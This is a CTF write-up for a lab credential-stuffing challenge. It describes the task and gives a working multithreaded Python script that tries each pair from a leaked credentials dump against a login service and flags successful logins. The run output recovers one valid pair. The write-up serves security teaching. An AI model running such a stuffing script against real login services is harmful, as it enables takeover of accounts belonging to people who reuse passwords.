---
title: "CyLab: Credential Stuffing"
date: 2026-11-22T15:34:25+01:00
draft: false
summary: "Credential stuffing is the automated injection of stolen username and password pairs (“credentials”) in to website login forms, in order to fraudulently gain access to user accounts."
# Platform / event, e.g. HackTheBox, TryHackMe, picoCTF
categories: ["CyLab Security Academy"]
# Techniques and tools, e.g. web, sqli, privesc, reversing, ghidra
tags: ["CyLab", "Medium", "Web Exploitation", "Credential Stuffing", "Password Reuse"]
---

## Overview

- **Platform:** CyLab Security Academy
- **Category:** Web Exploitation
- **Difficulty:** Medium

### Description
Credential stuffing is the automated injection of stolen username and password pairs (“credentials”) in to website login forms, in order to fraudulently gain access to user accounts.

Since many users will re-use the same password and username/email, when those credentials are exposed (by a database breach or phishing attack, for example) submitting those sets of stolen credentials into dozens or hundreds of other sites can allow an attacker to compromise those accounts too. Download the credentials dump here. There was a recent data breach at a famous department store, in which the login credentials of thousands of users were stolen and dumped online. You're hoping at least one person reused their credentials from the department store for an account at a local bank. Stuff those credentials and get the flag!

Connect to the service with ``nc xebec.cylabacademy.net 11355``

## Solution

### Recon
The credential dump has one ``username;password`` pair per line, separated by a semicolon. Connecting to the service shows a simple login, and a simple test revealed the failure message (important later):
```text
=========================================
Welcome to the Online Banking Service!
=========================================

Please enter your username & password to login.
Username: test
test
Password: test
test

Invalid username or password

```

### Automating the stuffing
I asked Claude to write a small Python script that connects to the service, attempts every credential pair in the dump, and flags any response that doesn't contain the failure message. ``credential_stuffing.py``:


```python
#!/usr/bin/env python3
import socket
from concurrent.futures import ThreadPoolExecutor

HOST, PORT = "chatelaine.cylabacademy.net", 36698
FAIL = b"Invalid username or password"

def recv_until(s, marker):
    buf = b""
    while marker not in buf:
        chunk = s.recv(4096)
        if not chunk:
            break
        buf += chunk
    return buf

def recv_all(s):
    buf = b""
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        buf += chunk
    return buf

def try_login(cred):
    user, pw = cred
    try:
        s = socket.create_connection((HOST, PORT), timeout=8)
        s.settimeout(8)
        recv_until(s, b"Username:")
        s.sendall(user.encode() + b"\n")
        recv_until(s, b"Password:")
        s.sendall(pw.encode() + b"\n")
        resp = recv_all(s)
        s.close()
        # a real verdict is non-empty; empty = dropped connection, not a hit
        if resp and FAIL not in resp:
            print(f"[+] {user}:{pw}")
    except Exception:
        pass

creds = [line.strip().split(";", 1) for line in open("creds-dump.txt") if ";" in line]

with ThreadPoolExecutor(max_workers=8) as ex:
    ex.map(try_login, creds)

```

Running the script identifies one valid credential pair:
```text
┌──(kali㉿kali)-[~/Downloads]
└─$ python3 credential_stuff.py
[+] fawn:thursday
```

Logging in with ``fawn:thursday`` is successful, and the flag is printed.
![alt text](image.png)